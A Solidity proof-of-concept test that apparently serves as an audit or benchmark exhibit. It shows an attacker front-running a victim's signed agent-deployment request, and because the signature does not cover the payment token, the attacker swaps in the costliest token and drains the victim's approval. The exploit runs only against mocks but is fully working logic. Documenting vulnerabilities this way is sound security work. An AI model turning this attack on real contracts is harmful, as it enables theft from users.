// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L07_r1 is ExhibitHarness {
    MockERC20 internal expensiveToken;
    address internal victim;
    address internal feeWallet;

    uint256 internal constant CHEAP_COST = 10e18;
    uint256 internal constant EXPENSIVE_COST = 1000e18;
    bytes32 internal constant PROJ = keccak256("frontrun-project");
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        feeWallet = blueprint.feeCollectionWalletAddress();
        victim = vm.addr(0xA11CE);

        _configureTokens();

        // Victim funds and approves the expensive token (extra approval beyond intended cheap token).
        expensiveToken.mint(victim, EXPENSIVE_COST);
        vm.prank(victim);
        expensiveToken.approve(address(blueprint), type(uint256).max);

        // Register measurements before any funds move.
        _victim(victim);
        _attacker(address(0xB0B));
        _protocol(feeWallet);
        _measureToken(address(expensiveToken));

        // Victim signs a deployment request; signature does not cover tokenAddress.
        bytes memory sig = _sign();

        // Attacker front-runs with the highest-cost payment token.
        vm.prank(address(0xB0B));
        blueprint.createAgentWithTokenWithSig(
            PROJ, PROPOSAL, address(0), SERVER, address(expensiveToken), sig
        );

        assertEq(expensiveToken.balanceOf(victim), 0, "victim did not pay expensive token");
        assertEq(
            expensiveToken.balanceOf(feeWallet),
            EXPENSIVE_COST,
            "fee wallet did not receive expensive cost"
        );
    }

    function _configureTokens() private {
        expensiveToken = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(expensiveToken));

        blueprint.setCreateAgentTokenCost(address(mockToken), CHEAP_COST);
        blueprint.setCreateAgentTokenCost(address(expensiveToken), EXPENSIVE_COST);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJ, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
